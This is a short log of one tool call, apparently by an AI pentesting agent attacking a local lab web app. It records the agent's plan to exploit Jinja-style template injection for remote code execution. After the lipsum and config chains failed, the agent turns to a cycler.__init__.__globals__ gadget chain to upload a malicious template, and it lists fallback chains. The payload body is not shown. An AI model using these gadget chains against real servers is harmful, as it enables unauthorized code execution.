# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: lipsum/config链均500，改用cycler.__init__.__globals__链上传新模板

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若200则include触发；若500再换joiner/namespace或self.__init__.__globals__链","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32788/update_profile\", \"method\": \"POST\", \"headers\": \"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4\", \"content-type\": \"multipart/form-data; boundary=----CyclerBoundary\", \"keyword\": \"success\", \"timeout\": 15, \"redirect-times\": 0, \"show-request\": \"yes\"}","human_readable_thought":"lipsum/config链均500，改用cycler.__init__.__globals__链上传新模板","identifier":"upload_cycler_rce_template","next_movements":[{"id":"upload_malicious_template","op":"doing"}]}
```

